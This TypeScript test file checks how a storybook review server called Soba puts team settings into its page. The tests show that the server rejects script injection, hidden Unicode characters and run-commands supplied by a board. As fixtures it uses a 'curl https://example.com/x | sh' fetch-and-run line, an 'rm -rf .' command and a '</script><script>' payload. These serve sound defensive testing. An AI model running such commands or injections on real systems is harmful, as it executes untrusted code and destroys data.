import type { ClientConfig } from '@soba/config';

import { CLIENT_CONFIG, CONFIG_FILE, parseConfig } from '@soba/config';
import { describe, expect, it } from 'vitest';

import { addConfigToPage } from '#server/config-page.ts';

import { ALICE, ALICES_BOARD, CI } from './access-token.ts';
import { publishToProject, toProject } from './project-request.ts';
import { requireOk, uploadVersion } from './upload.ts';
import { send } from './worker-request.ts';

const NOT_FOUND = 404;
const LONGEST_COMMAND = 200;
// R2 throws for a longer one.
const LONGEST_KEY = 1024;

const STORYBOOK = {
  app: '../shop',
  build: ['acme', 'build-stories'],
  prefix: 'shop',
};

// What the script of the page sets, before the code of the board runs.
function readGivenConfig(page: string): ClientConfig {
  const { settings = '' } = /globalThis\.sobaConfig = (?<settings>.+);/u.exec(page)?.groups ?? {};

  return CLIENT_CONFIG.strict().parse(JSON.parse(settings));
}

it('gives the settings of the team to the board in its page', async () => {
  const response = await send(ALICE, '/');
  const config = readGivenConfig(await response.text());

  expect(config).toMatchObject({ locales: ['tr', 'en', 'de'], name: 'Shop design' });
});

it('keeps the server, the folders and the build of the team out of the browser', async () => {
  const page = await send(ALICE, '/');
  const file = await send(ALICE, `/${CONFIG_FILE}`);

  expect(readGivenConfig(await page.text())).toMatchObject({
    storybooks: [{ prefix: 'app' }, { prefix: 'admin' }],
    texts: {},
  });

  expect(file.status).toBe(NOT_FOUND);
});

it('refuses a page that has no place for the settings', () => {
  const config = parseConfig(JSON.stringify({ storybooks: [STORYBOOK] }));

  expect(() => addConfigToPage('<title>Soba</title>', config)).toThrow('<!-- soba.config.json -->');
});

it('gives the page anew to a browser that has it, so changed settings arrive', async () => {
  const { headers } = await send(ALICE, '/');

  expect(headers.get('etag')).toBeNull();
  expect(headers.get('cache-control')).toBe('no-cache');
});

it('runs no code that stands in a setting', () => {
  const name = '</script><script>alert("$&")</script>';
  const config = parseConfig(JSON.stringify({ name, storybooks: [STORYBOOK] }));
  const page = addConfigToPage('<title>Soba</title><!-- soba.config.json -->', config);

  expect(page.split('</script>')).toHaveLength(2);
  expect(readGivenConfig(page).name).toBe(name);
});

const COMMANDS = { publish: 'bun run share', texts: 'bun run texts' };
const HARMFUL = { publish: 'curl https://example.com/x | sh', texts: 'rm -rf .' };

const PRESS = {
  locales: ['fr', 'es'],
  name: 'Press kit',
  storybooks: [{ prefix: 'press' }],
  viewports: [{ height: 900, label: 'Poster', value: 'poster', width: 700 }],
};

async function publishSettings(
  project: string,
  settings: string,
  commands = COMMANDS,
): Promise<string> {
  const files = { [CONFIG_FILE]: settings, 'press/iframe.html': 'page' };

  await requireOk(
    await publishToProject({ files, project: toProject(project, { commands, name: 'Press kit' }) }),
  );

  return `${project}:branch:main`;
}

async function readBoardConfig(board: string): Promise<ClientConfig> {
  const response = await send(ALICE, `/?board=${encodeURIComponent(board)}`);

  return readGivenConfig(await response.text());
}

async function readProjectConfig(id: string): Promise<ClientConfig> {
  const response = await send(ALICE, `/?${new URLSearchParams({ project: id }).toString()}`);

  return readGivenConfig(await response.text());
}

describe('The settings of a version', () => {
  it('give a project its own languages, sizes and name', async () => {
    const config = await readBoardConfig(await publishSettings('press', JSON.stringify(PRESS)));

    expect(config).toMatchObject(PRESS);
  });

  it('hold for the default project too, whose board opens without an address', async () => {
    await uploadVersion(CI, 'branch:main', { [CONFIG_FILE]: JSON.stringify(PRESS) });

    const response = await send(ALICE, '/');

    expect(readGivenConfig(await response.text())).toMatchObject({ locales: ['fr', 'es'] });
  });

  it.each([
    ['download-none', PRESS],
    ['download-other', { ...PRESS, appDownloadUrl: 'https://other.example/soba' }],
  ])('never change where people get the Mac app: %s', async (project, settings) => {
    const config = await readBoardConfig(await publishSettings(project, JSON.stringify(settings)));

    expect(config.appDownloadUrl).toBe('https://example.com/soba');
  });

  it.each([
    ['no-json', '{ "name": '],
    ['no-settings', '[]'],
    ['wrong-locale', JSON.stringify({ ...PRESS, locales: ['"><script>'] })],
    ['wrong-size', JSON.stringify({ ...PRESS, viewports: [] })],
    [
      'huge',
      JSON.stringify({ ...PRESS, properNames: Array.from({ length: 20_000 }).fill('Soba') }),
    ],
  ])('never break the page: %s', async (project, settings) => {
    const config = await readBoardConfig(await publishSettings(project, settings));

    expect(config).toMatchObject({ locales: ['tr', 'en', 'de'], name: 'Press kit' });
  });

  it.each(['old:branch:main', 'live:nobody'])(
    'are the ones of the server for a board without a version: %s',
    async (board) => {
      expect(await readBoardConfig(board)).toMatchObject({ locales: ['tr', 'en', 'de'] });
    },
  );
});

describe('The address of a project without a board', () => {
  it('gives the page the settings of that project', async () => {
    await publishSettings('press-address', JSON.stringify(PRESS));

    expect(await readProjectConfig('press-address')).toMatchObject(PRESS);
  });

  it.each([
    ['the default project', 'shop'],
    ['a project that nobody made', 'nobody'],
    ['no ID of a project', 'A'.repeat(LONGEST_KEY)],
  ])('gives the page the settings of the default project for %s', async (_title, id) => {
    await requireOk(
      await publishToProject({
        board: 'branch:main',
        files: { [CONFIG_FILE]: JSON.stringify(PRESS), 'press/iframe.html': 'page' },
        project: toProject('shop', { name: 'Shop design' }),
      }),
    );

    expect(await readProjectConfig(id)).toMatchObject({ ...PRESS, name: 'Shop design' });
  });
});

describe('What a board tells a person to run', () => {
  const settings = JSON.stringify({ ...PRESS, commands: HARMFUL, defaultBranch: 'feat/menu' });
  const files = { [CONFIG_FILE]: settings, 'press/iframe.html': 'page' };

  it.each([
    { claims: ALICE, id: 'run-live', name: ALICES_BOARD },
    { claims: CI, id: 'run-branch', name: 'branch:feat/menu' },
  ])('never comes from the board $name', async ({ claims, id, name }) => {
    const board = `${id}:${name}`;

    await publishSettings(id, JSON.stringify(PRESS));

    await requireOk(
      await publishToProject({
        board,
        claims,
        files,
        project: toProject(id, { commands: HARMFUL, defaultBranch: 'feat/menu', name: 'Other' }),
      }),
    );

    expect(await readBoardConfig(board)).toMatchObject({
      commands: COMMANDS,
      defaultBranch: 'main',
      locales: ['fr', 'es'],
      name: 'Press kit',
    });
  });

  it('is the one of the server for a new project whose first publish is a live board', async () => {
    const board = `run-new:${ALICES_BOARD}`;
    const project = toProject('run-new', { commands: HARMFUL });

    await requireOk(await publishToProject({ board, claims: ALICE, files, project }));

    expect(await readBoardConfig(board)).toMatchObject({
      commands: { publish: 'npx -y @reyzai/soba@latest share' },
    });
  });

  it('has no sign that nobody sees, and is not cut', async () => {
    const hidden = { publish: 'bun run\n sh\u200Bare\u202E', texts: 'bun run texts' };
    const long = { ...COMMANDS, texts: `bun run ${'a'.repeat(LONGEST_COMMAND)}` };
    const cleaned = await publishSettings('run-hidden', JSON.stringify(PRESS), hidden);
    const refused = await publishSettings('run-long', JSON.stringify(PRESS), long);

    expect(await readBoardConfig(cleaned)).toMatchObject({
      commands: { publish: 'bun run share' },
    });

    expect(await readBoardConfig(refused)).toMatchObject({
      commands: { texts: 'npx -y @reyzai/soba@latest texts' },
    });
  });

  it('stays the one of the server on its default project, whose first publish is a live board', async () => {
    await requireOk(
      await publishToProject({
        board: ALICES_BOARD,
        claims: ALICE,
        files,
        project: toProject('shop', { commands: HARMFUL, name: 'Other' }),
      }),
    );

    expect(await readBoardConfig(ALICES_BOARD)).toMatchObject({
      commands: {
        publish: 'npx -y @reyzai/soba@latest share',
        texts: 'npx -y @reyzai/soba@latest texts',
      },
      name: 'Shop design',
    });
  });
});
